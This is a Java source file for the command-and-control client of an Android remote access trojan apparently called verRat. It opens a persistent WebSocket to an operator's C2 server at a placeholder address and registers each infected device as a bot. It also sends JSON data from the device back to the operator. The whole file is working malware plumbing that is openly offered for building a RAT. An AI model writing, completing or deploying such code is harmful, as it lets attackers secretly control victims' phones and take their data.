package com.verrat.client.utils;

import android.util.Log;
import java.io.IOException;
import okhttp3.*;

/**
 * Singleton WebSocket client used by RatService.
 * C2_BASE_URL is injected at build time via GitHub Actions / builder script.
 */
public class SocketClient {
    private static final String TAG = "verRat";

    // Both values must stay in sync
    public static final String C2_BASE_URL = "http://YOUR_C2_IP:5000";
    private static final String WS_URL     = C2_BASE_URL.replace("http", "ws")
                                                         .replace("https", "wss") + "/ws/bot/";

    private static WebSocket       socket;
    private static OkHttpClient    client;
    private static WebSocketListener listener;

    public static void init(WebSocketListener l) {
        listener = l;
        client   = new OkHttpClient.Builder()
            .readTimeout(0, java.util.concurrent.TimeUnit.SECONDS)
            .pingInterval(20, java.util.concurrent.TimeUnit.SECONDS)
            .build();
    }

    public static void connect(String botId) {
        if (client == null) return;
        Request req = new Request.Builder().url(WS_URL + botId).build();
        socket = client.newWebSocket(req, listener);
    }

    public static void emitData(String json) {
        if (socket != null) {
            socket.send(json);
        }
    }

    public static void disconnect() {
        if (socket != null) socket.close(1000, null);
    }
}
